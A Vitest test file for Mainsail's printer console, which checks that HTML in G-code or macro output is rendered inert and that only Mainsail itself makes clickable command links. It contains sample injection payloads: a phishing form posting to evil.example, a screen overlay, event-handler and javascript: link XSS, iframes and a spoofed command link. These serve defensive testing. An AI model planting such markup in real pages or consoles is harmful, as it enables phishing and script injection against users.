// @vitest-environment jsdom
import { afterEach, describe, expect, it, vi } from 'vitest'
import { componentOptions } from '../setup/mount'
import ConsoleTableEntry from '@/components/console/ConsoleTableEntry.vue'
import ConsoleTextarea from '@/components/inputs/ConsoleTextarea.vue'
import { formatConsoleMessage } from '@/plugins/helpers'
import { actions } from '@/store/server/actions'
import { getters } from '@/store/server/getters'

vi.mock('@/plugins/toast', () => ({ toast: { error: vi.fn(), success: vi.fn(), info: vi.fn(), warning: vi.fn() } }))
vi.mock('@/plugins/router', () => ({ default: { currentRoute: { value: { path: '/' } } } }))
vi.mock('@/plugins/i18n', () => ({ default: { global: { t: (key: string) => key } } }))

// Console output is untrusted: a G-code file (M118) or a macro (RESPOND) can echo any markup. It must render as inert
// text, and only Mainsail may make a command link, which fills the console input when clicked.

const PAYLOADS = {
    'style tag': '// Heating<style>body{display:none}</style> done',
    'style attribute overlay':
        '// <div style="position:fixed;inset:0;z-index:99999;background:red">Click to continue</div>',
    'phishing form':
        '// <form action="https://evil.example/login">Password: <input name="password" type="password">' +
        '<select><option>a</option></select><textarea>t</textarea><button>Log in</button></form>',
    'external image': '// Printing <img src="https://evil.example/x.png"> started',
    'fake command link': '// <a class="command text-primary">FIRMWARE_RESTART</a>',
    'event handlers': '// <b onclick="window.__xss=1" onmouseover="window.__xss=2">bold</b>',
    'embedded content':
        '// <iframe src="https://evil.example"></iframe><object data="https://evil.example"></object>' +
        '<embed src="https://evil.example"><video src="https://evil.example/v.mp4"></video>' +
        '<audio src="https://evil.example/a.mp3"></audio><svg><a class="command">G28</a></svg><math><mi>x</mi></math>',
    'head elements':
        '// <link rel="stylesheet" href="https://evil.example/x.css"><meta http-equiv="refresh" content="0">' +
        '<base href="https://evil.example/">text',
}

const TEXT: Record<keyof typeof PAYLOADS, string> = {
    'style tag': 'Heating done',
    'style attribute overlay': 'Click to continue',
    // the text of the option and the textarea stays, as text
    'phishing form': 'Password: atLog in',
    'external image': 'Printing  started',
    'fake command link': 'FIRMWARE_RESTART',
    'event handlers': 'bold',
    'embedded content': '',
    'head elements': 'text',
}

const FORBIDDEN = [
    'style',
    'form',
    'input',
    'button',
    'select',
    'textarea',
    'iframe',
    'object',
    'embed',
    'svg',
    'math',
    'img',
    'video',
    'audio',
    'link',
    'meta',
    'base',
    'div',
    'span',
].join(', ')

function render(html: string): HTMLElement {
    const host = document.createElement('div')
    host.innerHTML = html
    document.body.append(host)
    return host
}

const expectInert = (host: HTMLElement) => {
    expect(host.querySelectorAll(FORBIDDEN)).toHaveLength(0)
    expect(host.querySelectorAll('[class], [style], [id]')).toHaveLength(0)
    for (const element of Array.from(host.querySelectorAll('*'))) {
        expect(element.getAttributeNames().filter((name) => name.startsWith('on'))).toEqual([])
    }
}

const commandClick = componentOptions<Record<string, (event: unknown) => void>>(ConsoleTableEntry).methods.commandClick

/** clicks every link in the rendered message the way ConsoleTableEntry does, returns the commands it emitted */
function clickLinks(html: string): string[] {
    const emitted: string[] = []
    const vm = { $emit: (_name: string, command: string) => emitted.push(command) }
    for (const link of Array.from(render(html).querySelectorAll('a'))) commandClick.call(vm, { target: link })
    return emitted
}

type AddEvent = (context: unknown, payload: unknown) => void
const addEvent = actions.addEvent as unknown as AddEvent

/** runs a message through the store action and returns what it commits */
function addedEvent(payload: Record<string, unknown>, filters: string[] = []) {
    const commit = vi.fn()
    addEvent({ commit, rootGetters: { 'gui/console/getConsolefilterRules': filters } }, payload)
    return commit.mock.calls.map(([, event]) => event as { formatMessage: string; type: string })[0]
}

afterEach(() => {
    document.body.innerHTML = ''
})

describe('console output from G-code and macros', () => {
    for (const [name, payload] of Object.entries(PAYLOADS) as [keyof typeof PAYLOADS, string][]) {
        it(`renders a ${name} as inert text`, () => {
            const host = render(formatConsoleMessage(payload))

            expectInert(host)
            expect(host.textContent).toBe(TEXT[name])
        })
    }

    it('keeps line breaks, emphasis and http(s) links', () => {
        const host = render(
            formatConsoleMessage(
                '// <b>Bold</b> <i>it</i> <strong>s</strong> <em>e</em> <u>u</u> <code>c</code>\n' +
                    '// see <a href="https://docs.mainsail.xyz/" target="_top">docs</a> ' +
                    '<a href="javascript:window.__xss=1">js</a> <a href="//evil.example">rel</a>'
            )
        )

        expectInert(host)
        expect(host.querySelectorAll('b, i, strong, em, u, code, br')).toHaveLength(7)
        const links = Array.from(host.querySelectorAll('a'))
        expect(links.map((link) => link.getAttribute('href'))).toEqual(['https://docs.mainsail.xyz/', null, null])
        expect(links[0].target).toBe('_blank')
        expect(links[0].rel).toBe('noopener noreferrer')
        expect(host.textContent).toBe('Bold it s e u csee docs js rel')
    })

    it('an injected command link cannot fill the console input', () => {
        expect(clickLinks(formatConsoleMessage(PAYLOADS['fake command link']))).toEqual([])
        expect(clickLinks(formatConsoleMessage(PAYLOADS['embedded content']))).toEqual([])
        expect(
            clickLinks(addedEvent({ message: PAYLOADS['fake command link'], type: 'response' }).formatMessage)
        ).toEqual([])
        // naming a class in the message does not make Mainsail link it
        expect(
            clickLinks(addedEvent({ message: '// <a class="command">G28</a> G28', type: 'response' }).formatMessage)
        ).toEqual([])
    })

    it('renders normal messages as before', () => {
        expect(formatConsoleMessage('ok')).toBe('ok')
        expect(formatConsoleMessage('// Klipper state: Ready')).toBe('Klipper state: Ready')
        expect(formatConsoleMessage('!! Move out of range: X<0 & Y>300')).toBe(
            'Move out of range: X&lt;0 &amp; Y&gt;300'
        )
        expect(formatConsoleMessage('B:21.3 /0.0 T0:22.0 /0.0')).toBe('B:21.3 /0.0 T0:22.0 /0.0')
        // "<b" starts a tag that never ends: as before, the parser drops it
        expect(formatConsoleMessage('ok a<b')).toBe('ok a')
        expect(formatConsoleMessage('// line one\n// line two')).toBe('line one<br>line two')
        expect(formatConsoleMessage('echo: hello\r\nworld')).toBe('hello<br>world')
        expect(formatConsoleMessage('!! Error one\n!! Error two')).toBe('Error one<br>Error two')
    })
})

describe('command links made by Mainsail', () => {
    it('a sent command is a link that fills the input with the command', () => {
        const event = addedEvent({ message: 'G28 X', type: 'command' })

        expect(event.formatMessage).toBe('<a class="command text-primary">G28 X</a>')
        expect(clickLinks(event.formatMessage)).toEqual(['G28 X'])
    })

    it('a sent command with markup in it stays inert', () => {
        const event = addedEvent({
            message: 'M118 <img src="https://evil.example/x"><b style="x">hi</b>',
            type: 'command',
        })

        expect(event.formatMessage).toBe('<a class="command text-primary">M118 <b>hi</b></a>')
    })

    it('the help text links HELP', () => {
        const events = (getters.getConsoleEvents as (...args: unknown[]) => (r: boolean) => unknown[])(
            { events: [], console_cleared_this_session: false },
            {},
            {},
            {}
        )(true) as { formatMessage: string; message: string }[]
        const help = events[0]

        expect(help.message).not.toContain('<')
        expect(help.formatMessage).toContain('- Type <a class="command text-primary">HELP</a> to get a list')
        expect(clickLinks(help.formatMessage)).toEqual(['HELP'])
    })

    it('an autocomplete list links the command names, its help texts stay inert', () => {
        const dispatch = vi.fn()
        const vm = {
            gcode: 'G',
            helplist: [
                { command: 'G28', help: 'Home <img src="https://evil.example/x"> the axes' },
                { command: 'G29', help: '<a class="command">FIRMWARE_RESTART</a> mesh' },
            ],
            getTextarea: () => ({ selectionStart: 1 }),
            updateGcode: vi.fn(),
            $store: { dispatch },
        }

        componentOptions<Record<string, (event: Event) => void>>(ConsoleTextarea).methods.onAutocomplete.call(
            vm,
            new Event('keydown')
        )

        const payload = dispatch.mock.calls[0][1]
        expect(payload).toEqual({
            message:
                'G28: Home <img src="https://evil.example/x"> the axes\nG29: <a class="command">FIRMWARE_RESTART</a> mesh',
            type: 'autocomplete',
            commands: ['G28', 'G29'],
        })

        const event = addedEvent(payload)
        expect(event.type).toBe('autocomplete')
        expect(event.formatMessage).toBe(
            '<a class="command font-weight-bold">G28</a>: Home  the axes<br>' +
                '<a class="command font-weight-bold">G29</a>: <a>FIRMWARE_RESTART</a> mesh'
        )
        expect(clickLinks(event.formatMessage)).toEqual(['G28', 'G29'])
    })

    it('links whole words only', () => {
        expect(formatConsoleMessage('G28 G280 XG28 G28.', { commands: ['G28'] })).toBe(
            '<a class="command">G28</a> G280 XG28 <a class="command">G28</a>.'
        )
        expect(formatConsoleMessage('a <b>G28</b>', { commands: ['G28', ''], commandClass: '"><img src=x>' })).toBe(
            'a <b><a class="command">G28</a></b>'
        )
    })
})

describe('console filters', () => {
    it('hides temperature reports with the hide-temperatures rule', () => {
        const rule = '^(?:ok\\s+)?(B|C|T\\d*):'

        expect(addedEvent({ message: 'B:21.3 /0.0 T0:22.0 /0.0', type: 'response' }, [rule])).toBeUndefined()
        expect(addedEvent({ message: 'ok B:21.3 /0.0 T0:22.0 /0.0', type: 'response' }, [rule])).toBeUndefined()
        expect(addedEvent({ message: '// Klipper state: Ready', type: 'response' }, [rule]).formatMessage).toBe(
            'Klipper state: Ready'
        )
    })
})
